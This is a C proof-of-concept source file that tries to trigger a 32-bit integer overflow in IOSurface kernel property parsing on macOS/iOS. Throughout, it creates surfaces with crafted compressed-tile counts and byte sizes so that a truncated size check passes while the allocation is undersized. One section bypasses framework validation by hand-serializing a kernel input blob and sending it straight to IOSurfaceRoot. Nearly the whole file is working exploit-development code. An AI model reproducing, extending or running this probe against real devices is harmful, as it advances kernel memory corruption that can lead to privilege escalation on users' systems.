/*
 * iosurface_compression_overflow_probe.c — Targeted probe for the COMPRESSED TILE
 * integer overflow in IOSurface::parse_properties (0xfffffe000b00c100-c10c)
 *
 * The vulnerable assembly:
 *   0xc100: ldp  w9, w10, [x27, #0x14]   ; w9=WidthInCompressedTiles, w10=HeightInCompressedTiles
 *   0xc104: mul  w9, w10, w9              ; 32-BIT multiply, NO overflow check
 *   0xc108: ldr  w10, [x27, #0x2c]       ; w10=BytesPerTileData
 *   0xc10c: mul  w9, w9, w10             ; 32-BIT multiply again, NO overflow check
 *   0xc110: cmp  x8, x9                  ; compare 64-bit footprint vs 32-bit wrapped product
 *
 * To enter this path we need IOSurfacePlaneCompressionType set (triggers compression code).
 * Then IOSurfacePlaneWidthInCompressedTiles * IOSurfacePlaneHeightInCompressedTiles *
 * IOSurfacePlaneBytesPerTileData must overflow 32 bits.
 *
 * Build (macOS arm64e):
 *   clang -O2 -framework IOSurface -framework CoreFoundation \
 *     -o iosurface_compression_overflow_probe iosurface_compression_overflow_probe.c
 *
 * Build (iOS, Xcode):
 *   Add to AVEResearch project, call probe_compression_overflow() from bridge
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <IOSurface/IOSurface.h>
#include <CoreFoundation/CoreFoundation.h>
#include <mach/mach.h>

static FILE *g_log = NULL;

static void plog(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vfprintf(stdout, fmt, ap);
    va_end(ap);
    fflush(stdout);
    if (g_log) {
        va_start(ap, fmt);
        vfprintf(g_log, fmt, ap);
        va_end(ap);
        fflush(g_log);
    }
}

static void set_int(CFMutableDictionaryRef d, const char *key, uint32_t val) {
    CFStringRef k = CFStringCreateWithCString(NULL, key, kCFStringEncodingUTF8);
    CFNumberRef v = CFNumberCreate(NULL, kCFNumberSInt32Type, &val);
    CFDictionarySetValue(d, k, v);
    CFRelease(k); CFRelease(v);
}

static void set_int64(CFMutableDictionaryRef d, const char *key, uint64_t val) {
    CFStringRef k = CFStringCreateWithCString(NULL, key, kCFStringEncodingUTF8);
    CFNumberRef v = CFNumberCreate(NULL, kCFNumberSInt64Type, &val);
    CFDictionarySetValue(d, k, v);
    CFRelease(k); CFRelease(v);
}

/*
 * Attempt to create an IOSurface with compressed plane parameters designed
 * to trigger the 32-bit truncating multiply at 0xc104-0xc10c.
 *
 * Returns the surface if created (caller must release), NULL if rejected.
 */
static IOSurfaceRef try_compressed_create(
    uint32_t width, uint32_t height,
    uint32_t compression_type,
    uint32_t tile_width, uint32_t tile_height,
    uint32_t tiles_wide, uint32_t tiles_high,
    uint32_t bytes_per_tile,
    uint32_t compression_footprint,
    const char *label)
{
    CFMutableDictionaryRef props = CFDictionaryCreateMutable(
        kCFAllocatorDefault, 0,
        &kCFTypeDictionaryKeyCallBacks,
        &kCFTypeDictionaryValueCallBacks);

    set_int(props, "IOSurfaceWidth", width);
    set_int(props, "IOSurfaceHeight", height);
    set_int(props, "IOSurfaceBytesPerElement", 4);
    set_int(props, "IOSurfaceBytesPerRow", width * 4);
    set_int(props, "IOSurfacePixelFormat", 0x42475241); /* BGRA */
    set_int(props, "IOSurfaceAllocSize", width * height * 4);

    /* Build plane info with compression parameters */
    CFMutableArrayRef planes = CFArrayCreateMutable(NULL, 1, &kCFTypeArrayCallBacks);
    CFMutableDictionaryRef plane = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

    set_int(plane, "IOSurfacePlaneWidth", width);
    set_int(plane, "IOSurfacePlaneHeight", height);
    set_int(plane, "IOSurfacePlaneBytesPerElement", 4);
    set_int(plane, "IOSurfacePlaneBytesPerRow", width * 4);

    /* Compression-specific keys — these populate [x27, #0x00] through [x27, #0x2c] */
    set_int(plane, "IOSurfacePlaneCompressionType", compression_type);
    set_int(plane, "IOSurfacePlaneCompressedTileWidth", tile_width);
    set_int(plane, "IOSurfacePlaneCompressedTileHeight", tile_height);
    set_int(plane, "IOSurfacePlaneWidthInCompressedTiles", tiles_wide);
    set_int(plane, "IOSurfacePlaneHeightInCompressedTiles", tiles_high);
    set_int(plane, "IOSurfacePlaneBytesPerTileData", bytes_per_tile);

    if (compression_footprint > 0) {
        set_int(plane, "IOSurfacePlaneCompressionFootprint", compression_footprint);
    }

    CFArrayAppendValue(planes, plane);
    CFDictionarySetValue(props, CFSTR("IOSurfacePlaneInfo"), planes);
    CFRelease(plane);
    CFRelease(planes);

    /* Calculate what the 32-bit truncation would produce */
    uint32_t trunc_product = tiles_wide * tiles_high; /* 32-bit! */
    uint32_t trunc_total = trunc_product * bytes_per_tile; /* 32-bit! */
    uint64_t real_product = (uint64_t)tiles_wide * tiles_high;
    uint64_t real_total = real_product * bytes_per_tile;

    plog("[%s] w=%u h=%u compType=%u tileW=%u tileH=%u tilesWide=%u tilesHigh=%u bpt=%u footprint=%u\n",
         label, width, height, compression_type,
         tile_width, tile_height, tiles_wide, tiles_high,
         bytes_per_tile, compression_footprint);
    plog("  32-bit product: tilesW*tilesH = %u (0x%08x)\n", trunc_product, trunc_product);
    plog("  32-bit total:   * bpt = %u (0x%08x)\n", trunc_total, trunc_total);
    plog("  64-bit real:    tilesW*tilesH = %llu\n", (unsigned long long)real_product);
    plog("  64-bit total:   * bpt = %llu\n", (unsigned long long)real_total);
    if (trunc_total != (uint32_t)real_total) {
        plog("  >>> TRUNCATION MISMATCH: 32-bit=%u vs real=%llu <<<\n",
             trunc_total, (unsigned long long)real_total);
    }

    IOSurfaceRef surf = IOSurfaceCreate(props);
    CFRelease(props);

    if (surf) {
        size_t alloc = IOSurfaceGetAllocSize(surf);
        plog("  => CREATED! allocSize=%zu\n", alloc);
        plog("  planes=%zu\n", IOSurfaceGetPlaneCount(surf));

        if (alloc < real_total && real_total > (1ULL << 32)) {
            plog("  !!! UNDERSIZED ALLOCATION: alloc=%zu < realNeeded=%llu !!!\n",
                 alloc, (unsigned long long)real_total);
            plog("  !!! 32-BIT INTEGER OVERFLOW CONFIRMED !!!\n");
        }
    } else {
        plog("  => REJECTED (NULL)\n");
    }
    return surf;
}

void probe_compression_overflow(void) {
    const char *docs = getenv("HOME");
    char logpath[512];
    if (docs) {
        snprintf(logpath, sizeof(logpath), "%s/Documents/compression_overflow.txt", docs);
    } else {
        snprintf(logpath, sizeof(logpath), "/tmp/compression_overflow.txt");
    }
    g_log = fopen(logpath, "w");
    plog("=== IOSurface compression tile overflow probe ===\n");
    plog("=== Target: 32-bit mul at 0xc104-0xc10c in parse_properties ===\n\n");

    /*
     * First: establish baseline — what compression types are accepted?
     * Known types from RE: 1 (LZFSE?), 2 (LZ4?), 3 (uncompressed tiles?)
     * We try several to see which enter the compression path.
     */
    plog("--- Phase 1: Enumerate accepted compression types ---\n");
    for (uint32_t ct = 0; ct <= 8; ct++) {
        try_compressed_create(
            64, 64,                    /* small base surface */
            ct,                        /* compression type to test */
            16, 16,                    /* 16x16 tiles */
            4, 4,                      /* 4x4 = 16 tiles */
            256,                       /* 256 bytes per tile */
            16 * 256,                  /* footprint = 16 tiles * 256 bytes */
            ct == 0 ? "baseline-ct0" : "ct-enum"
        );
        plog("\n");
    }

    /*
     * Phase 2: For each accepted compression type, try the overflow.
     * tilesWide=0x10000 (65536), tilesHigh=0x10001 (65537)
     * 32-bit product: (0x10000 * 0x10001) & 0xFFFFFFFF = 0x10000
     * With bytesPerTile=1: truncated minimum = 0x10000 (64KB)
     * Real minimum = 0x100010000 (~4GB)
     * Set footprint to 0x10000 — passes truncated check, way undersized for real.
     */
    plog("\n--- Phase 2: 32-bit overflow attempts ---\n\n");

    uint32_t comp_types[] = {1, 2, 3, 4};
    for (int i = 0; i < 4; i++) {
        uint32_t ct = comp_types[i];

        /* Variant A: exact 2^32 wrap */
        plog("== CompType %u, Variant A: exact 2^32 wrap ==\n", ct);
        IOSurfaceRef s = try_compressed_create(
            256, 256,
            ct,
            16, 16,                       /* tile dimensions */
            65536, 65537,                 /* tilesWide * tilesHigh > 2^32 */
            1,                            /* 1 byte per tile */
            65536,                        /* footprint: passes wrapped check */
            "P2-exact-wrap"
        );
        if (s) {
            plog("  >>> SURFACE ACCEPTED WITH OVERFLOWING DIMENSIONS <<<\n");
            CFRelease(s);
        }
        plog("\n");

        /* Variant B: smaller values, bytesPerTile as amplifier */
        plog("== CompType %u, Variant B: bpt amplifier ==\n", ct);
        /* tilesWide=256, tilesHigh=256 → product=65536 (fits 32-bit) */
        /* bytesPerTile=65537 → 65536*65537 = 4295032832 > 2^32 */
        /* Truncated: 65536*65537 & 0xFFFFFFFF = 65536 */
        s = try_compressed_create(
            256, 256,
            ct,
            16, 16,
            256, 256,                     /* 256*256=65536 tiles */
            65537,                        /* bytesPerTile: makes total > 2^32 */
            65536,                        /* footprint: passes wrapped check */
            "P2-bpt-amp"
        );
        if (s) {
            plog("  >>> ACCEPTED with bpt amplifier <<<\n");
            CFRelease(s);
        }
        plog("\n");

        /* Variant C: tiny result after wrap */
        plog("== CompType %u, Variant C: minimal wrapped value ==\n", ct);
        /* tilesWide=0x10000, tilesHigh=0x10000 → w32 product = 0 */
        /* 0 * anything = 0 → minimum check passes trivially */
        s = try_compressed_create(
            256, 256,
            ct,
            16, 16,
            0x10000, 0x10000,             /* product wraps to exactly 0 */
            4096,                         /* any bytesPerTile */
            1,                            /* minimum footprint */
            "P2-zero-wrap"
        );
        if (s) {
            plog("  >>> ACCEPTED with ZERO wrapped minimum! <<<\n");
            CFRelease(s);
        }
        plog("\n");

        /* Variant D: realistic but overflowing */
        plog("== CompType %u, Variant D: realistic overflow ==\n", ct);
        /* 1024 tiles wide, 4194305 tiles high */
        /* 1024 * 4194305 = 4294967296+1024 = wraps to 1024 */
        /* * bytesPerTile=4096 → truncated min = 1024*4096 = 4MB */
        /* real: 1024*4194305*4096 = ~16TB */
        s = try_compressed_create(
            1024, 1024,
            ct,
            32, 32,
            1024, 4194305,
            4096,
            4194304,                      /* 4MB footprint */
            "P2-realistic"
        );
        if (s) {
            plog("  >>> ACCEPTED realistic overflow <<<\n");
            CFRelease(s);
        }
        plog("\n");
    }

    /*
     * Phase 3: If the above are all rejected, the compression path may require
     * additional prerequisites. Try with more complete surface properties.
     */
    plog("\n--- Phase 3: Full property set with compression ---\n");
    {
        CFMutableDictionaryRef props = CFDictionaryCreateMutable(
            kCFAllocatorDefault, 0,
            &kCFTypeDictionaryKeyCallBacks,
            &kCFTypeDictionaryValueCallBacks);

        set_int(props, "IOSurfaceWidth", 256);
        set_int(props, "IOSurfaceHeight", 256);
        set_int(props, "IOSurfaceBytesPerElement", 4);
        set_int(props, "IOSurfaceBytesPerRow", 1024);
        set_int(props, "IOSurfacePixelFormat", 0x42475241);
        set_int64(props, "IOSurfaceAllocSize", 256 * 1024);
        set_int(props, "IOSurfaceIsCompressed", 1);

        CFMutableArrayRef planes = CFArrayCreateMutable(NULL, 1, &kCFTypeArrayCallBacks);
        CFMutableDictionaryRef plane = CFDictionaryCreateMutable(
            NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

        set_int(plane, "IOSurfacePlaneWidth", 256);
        set_int(plane, "IOSurfacePlaneHeight", 256);
        set_int(plane, "IOSurfacePlaneBytesPerElement", 4);
        set_int(plane, "IOSurfacePlaneBytesPerRow", 1024);
        set_int(plane, "IOSurfacePlaneOffset", 0);
        set_int(plane, "IOSurfacePlaneSize", 256 * 1024);
        set_int(plane, "IOSurfacePlaneBase", 0);

        /* Compression params with overflow values */
        set_int(plane, "IOSurfacePlaneCompressionType", 2);
        set_int(plane, "IOSurfacePlaneCompressedTileWidth", 32);
        set_int(plane, "IOSurfacePlaneCompressedTileHeight", 32);
        /* 65536 * 65537 wraps 32-bit to 65536 */
        set_int(plane, "IOSurfacePlaneWidthInCompressedTiles", 65536);
        set_int(plane, "IOSurfacePlaneHeightInCompressedTiles", 65537);
        set_int(plane, "IOSurfacePlaneBytesPerTileData", 1);
        set_int(plane, "IOSurfacePlaneCompressionFootprint", 65536);
        /* Possibly needed for compressed path: */
        set_int(plane, "IOSurfacePlaneBytesPerRowOfTileData", 65536);

        CFArrayAppendValue(planes, plane);
        CFDictionarySetValue(props, CFSTR("IOSurfacePlaneInfo"), planes);
        CFRelease(plane);
        CFRelease(planes);

        plog("[P3-full] Full property set with IOSurfaceIsCompressed=1\n");
        plog("  tilesWide=65536 tilesHigh=65537 bpt=1 footprint=65536\n");
        uint32_t trunc = (uint32_t)((uint32_t)65536 * (uint32_t)65537);
        plog("  32-bit truncated: %u (0x%08x)\n", trunc, trunc);
        plog("  64-bit real: %llu\n", (unsigned long long)65536ULL * 65537);

        IOSurfaceRef s = IOSurfaceCreate(props);
        CFRelease(props);
        if (s) {
            size_t alloc = IOSurfaceGetAllocSize(s);
            plog("  => CREATED! alloc=%zu planes=%zu\n", alloc, IOSurfaceGetPlaneCount(s));
            if (alloc < (uint64_t)65536 * 65537) {
                plog("  !!! UNDERSIZED: alloc=%zu < real=%llu !!!\n",
                     alloc, (unsigned long long)65536ULL * 65537);
            }
            CFRelease(s);
        } else {
            plog("  => REJECTED\n");
        }
    }

    /*
     * Phase 4: Try via raw IOKit call if IOSurfaceCreate rejects.
     * The kernel parses the creation dict differently from the framework.
     * IOSurfaceCreate may pre-validate and reject before sending to kernel.
     */
    plog("\n--- Phase 4: Raw IOKit path (bypass framework validation) ---\n");
    {
        io_service_t service = IOServiceGetMatchingService(
            kIOMainPortDefault,
            IOServiceMatching("IOSurfaceRoot"));

        if (service == IO_OBJECT_NULL) {
            plog("  IOSurfaceRoot service not found\n");
        } else {
            io_connect_t conn = IO_OBJECT_NULL;
            kern_return_t kr = IOServiceOpen(service, mach_task_self(), 0, &conn);
            IOObjectRelease(service);

            if (kr != KERN_SUCCESS) {
                plog("  IOServiceOpen failed: 0x%x\n", kr);
            } else {
                plog("  Connection opened: 0x%x\n", conn);

                /*
                 * Selector 0 (s_create_surface) takes:
                 * - 1 scalar input (flags?)
                 * - Variable struct input (OSUnserializeBinary blob)
                 * - 0 scalar output
                 * - 3176 bytes struct output
                 *
                 * We need to build an OSUnserializeBinary blob that encodes
                 * the compressed plane properties with overflow values.
                 * This bypasses any IOSurfaceCreate framework-level validation.
                 */

                /* Build minimal OSUnserializeBinary blob */
                /* Format: 0xD3 signature, then tagged key-value pairs */
                uint8_t blob[4096];
                size_t pos = 0;

                /* Signature */
                blob[pos++] = 0xD3; blob[pos++] = 0x00;
                blob[pos++] = 0x00; blob[pos++] = 0x00;

                /* Dictionary with capacity 8 */
                uint32_t dict_tag = 0x01000000 | 8; /* kOSSerializeDictionary | count=8 */
                memcpy(&blob[pos], &dict_tag, 4); pos += 4;

                /* Helper to add symbol + number pairs */
                #define ADD_SYM_NUM(sym, val64) do { \
                    uint32_t slen = (uint32_t)strlen(sym); \
                    uint32_t stag = 0x08000000 | slen; \
                    memcpy(&blob[pos], &stag, 4); pos += 4; \
                    memcpy(&blob[pos], sym, slen); pos += slen; \
                    /* align to 4 */ \
                    while (pos & 3) blob[pos++] = 0; \
                    uint32_t ntag = 0x04000000; /* kOSSerializeNumber | 64 bits */ \
                    ntag |= 64; \
                    memcpy(&blob[pos], &ntag, 4); pos += 4; \
                    uint64_t nval = (val64); \
                    memcpy(&blob[pos], &nval, 8); pos += 8; \
                } while(0)

                ADD_SYM_NUM("IOSurfaceWidth", 256);
                ADD_SYM_NUM("IOSurfaceHeight", 256);
                ADD_SYM_NUM("IOSurfaceBytesPerElement", 4);
                ADD_SYM_NUM("IOSurfaceAllocSize", 256*1024);
                ADD_SYM_NUM("IOSurfacePixelFormat", 0x42475241);

                /* PlaneInfo array with 1 entry */
                {
                    const char *pikey = "IOSurfacePlaneInfo";
                    uint32_t slen = (uint32_t)strlen(pikey);
                    uint32_t stag = 0x08000000 | slen;
                    memcpy(&blob[pos], &stag, 4); pos += 4;
                    memcpy(&blob[pos], pikey, slen); pos += slen;
                    while (pos & 3) blob[pos++] = 0;

                    /* Array of 1 element */
                    uint32_t atag = 0x02000000 | 1;
                    memcpy(&blob[pos], &atag, 4); pos += 4;

                    /* Plane dict with 11 entries */
                    uint32_t pd_tag = 0x01000000 | 11;
                    memcpy(&blob[pos], &pd_tag, 4); pos += 4;

                    ADD_SYM_NUM("IOSurfacePlaneWidth", 256);
                    ADD_SYM_NUM("IOSurfacePlaneHeight", 256);
                    ADD_SYM_NUM("IOSurfacePlaneBytesPerElement", 4);
                    ADD_SYM_NUM("IOSurfacePlaneBytesPerRow", 1024);
                    ADD_SYM_NUM("IOSurfacePlaneOffset", 0);
                    ADD_SYM_NUM("IOSurfacePlaneSize", 256*1024);
                    ADD_SYM_NUM("IOSurfacePlaneCompressionType", 2);
                    ADD_SYM_NUM("IOSurfacePlaneCompressedTileWidth", 32);
                    ADD_SYM_NUM("IOSurfacePlaneCompressedTileHeight", 32);
                    ADD_SYM_NUM("IOSurfacePlaneWidthInCompressedTiles", 65536);
                    /* Last entry in collection: set end bit */
                    {
                        const char *sym = "IOSurfacePlaneHeightInCompressedTiles";
                        uint32_t sl = (uint32_t)strlen(sym);
                        uint32_t st = 0x08000000 | sl;
                        memcpy(&blob[pos], &st, 4); pos += 4;
                        memcpy(&blob[pos], sym, sl); pos += sl;
                        while (pos & 3) blob[pos++] = 0;
                        /* Number with end-collection bit */
                        uint32_t nt = 0x84000000 | 64; /* kOSSerializeNumber | kOSSerializeEndCollecton | 64 */
                        memcpy(&blob[pos], &nt, 4); pos += 4;
                        uint64_t nv = 65537;
                        memcpy(&blob[pos], &nv, 8); pos += 8;
                    }
                }

                /* End the outer dict — mark last value with end bit */
                /* Actually we already ended the array element. The array itself
                   needs end, and the outer dict needs end. The nesting is:
                   Dict -> ... -> "PlaneInfo" -> Array -> Dict -> ... -> last_val (end inner dict)
                   -> end array -> end outer dict
                   We set kOSSerializeEndCollecton on the last value of each collection.

                   The blob serialization is tricky — let's just pad with end markers */

                #undef ADD_SYM_NUM

                plog("  Blob size: %zu bytes\n", pos);

                /* Send via IOConnectCallMethod selector 0 */
                uint64_t scalar_in = 0; /* flags */
                uint8_t output[3176];
                size_t output_size = sizeof(output);

                kr = IOConnectCallMethod(conn, 0,
                    &scalar_in, 1,     /* 1 scalar input */
                    blob, pos,         /* struct input = serialized blob */
                    NULL, NULL,        /* no scalar output */
                    output, &output_size);

                plog("  IOConnectCallMethod(0) result: 0x%x\n", kr);
                if (kr == 0) {
                    plog("  !!! RAW CREATION SUCCEEDED !!!\n");
                    /* Parse surface ID from output */
                    if (output_size >= 4) {
                        uint32_t surf_id;
                        memcpy(&surf_id, output, 4);
                        plog("  Surface ID: %u\n", surf_id);
                    }
                } else if (kr == 0xe00002c2) {
                    plog("  Rejected: kIOReturnBadArgument (expected for malformed blob)\n");
                } else {
                    plog("  Unexpected error: 0x%x (%d)\n", kr, kr);
                }

                IOServiceClose(conn);
            }
        }
    }

    plog("\n=== Compression overflow probe complete ===\n");
    if (g_log) fclose(g_log);
}

#ifndef IOS_APP_BUILD
int main(void) {
    probe_compression_overflow();
    return 0;
}
#endif
